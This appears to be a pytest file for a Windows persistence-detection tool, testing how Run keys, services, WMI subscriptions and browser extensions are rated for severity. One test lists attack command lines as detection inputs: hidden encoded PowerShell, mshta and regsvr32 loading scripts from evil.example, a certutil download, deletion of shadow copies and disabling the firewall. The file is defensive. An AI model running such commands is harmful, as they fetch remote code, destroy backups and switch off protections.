"""Flag rules for persistence entries.

The severity expectations here encode the project rule: an unsigned binary in a
user-writable folder is Medium, never High, and a stock Microsoft binary in a
protected folder produces no finding at all.
"""

from __future__ import annotations

import os
from pathlib import Path

from hth.collectors.persistence.models import (
    LOC_EXTENSION,
    LOC_RUN,
    LOC_SERVICE,
    LOC_WMI,
    PersistenceEntry,
)
from hth.collectors.persistence.rules import (
    evaluate,
    is_system_path,
    is_user_writable,
    lolbin_matches,
)


def make_entry(**kwargs) -> PersistenceEntry:
    defaults = dict(
        location=LOC_RUN,
        key_path="HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
        name="Test",
        command='"C:\\Tools\\thing.exe"',
        resolved_path=r"C:\Tools\thing.exe",
    )
    defaults.update(kwargs)
    entry = PersistenceEntry(**defaults)
    entry.compute_entry_key()
    return entry


def test_user_writable_detection():
    assert is_user_writable(r"C:\Users\bob\AppData\Roaming\x\x.exe")
    assert is_user_writable(r"C:\ProgramData\Vendor\agent.exe")
    assert not is_user_writable(r"C:\Windows\System32\svchost.exe")
    # Microsoft's own AppData/ProgramData trees are ACL-protected.
    assert not is_user_writable(r"C:\ProgramData\Microsoft\Windows Defender\Platform\x\MsMpEng.exe")
    assert not is_user_writable(r"C:\Users\bob\AppData\Local\Microsoft\Edge\msedge.exe")


def test_system_path_detection():
    assert is_system_path(str(Path(os.environ["SystemRoot"]) / "System32" / "x.exe"))
    assert not is_system_path(r"C:\Users\bob\AppData\Local\x.exe")


def test_unsigned_binary_in_user_writable_folder_is_medium():
    entry = make_entry(
        resolved_path=r"C:\Users\bob\AppData\Roaming\evil\evil.exe",
        command=r"C:\Users\bob\AppData\Roaming\evil\evil.exe",
        sig_status="unsigned",
    )
    findings = evaluate(entry)
    unsigned = [f for f in findings if "Unsigned" in f.title]
    assert len(unsigned) == 1
    assert unsigned[0].severity == "medium"


def test_unsigned_binary_in_system_folder_is_low():
    entry = make_entry(resolved_path=r"C:\Windows\System32\odd.dll", sig_status="unsigned")
    unsigned = [f for f in evaluate(entry) if "Unsigned" in f.title]
    assert unsigned and unsigned[0].severity == "low"


def test_high_severity_is_never_claimed_by_a_rule():
    entry = make_entry(
        resolved_path=r"C:\Users\bob\Downloads\x.exe",
        command=r"C:\Users\bob\Downloads\x.exe -enc ABC",
        sig_status="unsigned",
    )
    assert all(f.severity != "high" for f in evaluate(entry))


def test_signed_microsoft_binary_has_no_finding():
    entry = make_entry(
        resolved_path=os.path.join(os.environ["SystemRoot"], "System32", "notepad.exe"),
        command=os.path.join(os.environ["SystemRoot"], "System32", "notepad.exe"),
        sig_status="valid",
        signer="Microsoft Windows",
    )
    assert evaluate(entry) == []


def test_lolbin_rules_cover_common_tricks():
    cases = [
        "powershell.exe -nop -w hidden -enc SQBFAFgA",
        "mshta.exe https://evil.example/a.hta",
        "regsvr32.exe /i:http://evil.example/a.sct scrobj.dll",
        "certutil.exe -urlcache -f http://x/y.exe y.exe",
        "vssadmin.exe delete shadows /all /quiet",
        "netsh advfirewall set allprofiles state off",
    ]
    for command in cases:
        assert lolbin_matches(command), command


def test_benign_command_line_has_no_lolbin_hit():
    assert lolbin_matches(r'"C:\Program Files\App\app.exe" --minimized') == []


def test_new_entry_is_flagged_once_with_stable_key():
    entry = make_entry(sig_status="valid")
    first = evaluate(entry, is_new=True)
    second = evaluate(entry, is_new=True)
    assert [f.dedupe_key for f in first] == [f.dedupe_key for f in second]
    assert any("New auto-start entry" in f.title for f in first)


def test_orphaned_entry_is_reported_only_when_requested():
    entry = make_entry(resolved_path=r"C:\nope\missing.exe", sig_status="valid")
    assert not [f for f in evaluate(entry) if "Orphaned" in f.title]
    assert any("Orphaned" in f.title for f in evaluate(entry, report_orphan=True))


def test_wmi_subscription_is_informational():
    entry = make_entry(location=LOC_WMI, name="SCM Event Log Filter", command="SELECT * FROM x")
    wmi = [f for f in evaluate(entry) if "WMI" in f.title]
    assert wmi and wmi[0].severity == "info"


def test_extension_needs_more_than_all_sites_to_be_medium():
    broad = make_entry(
        location=LOC_EXTENSION,
        name="Ad blocker",
        command="",
        resolved_path=None,
        raw={"risk_score": 3, "risk_reasons": ["access to all sites"]},
    )
    scores = [f.severity for f in evaluate(broad)]
    assert "medium" not in scores

    risky = make_entry(
        location=LOC_EXTENSION,
        name="Stealer?",
        command="",
        resolved_path=None,
        raw={
            "risk_score": 7,
            "risk_reasons": ["access to all sites", "can read cookies", "can intercept web requests"],
        },
    )
    assert any(f.severity == "medium" for f in evaluate(risky))


def test_service_entries_produce_no_findings_for_signed_binaries():
    entry = make_entry(
        location=LOC_SERVICE,
        resolved_path=os.path.join(os.environ["SystemRoot"], "System32", "svchost.exe"),
        command="C:\\Windows\\System32\\svchost.exe -k netsvcs",
        sig_status="valid",
    )
    assert evaluate(entry) == []
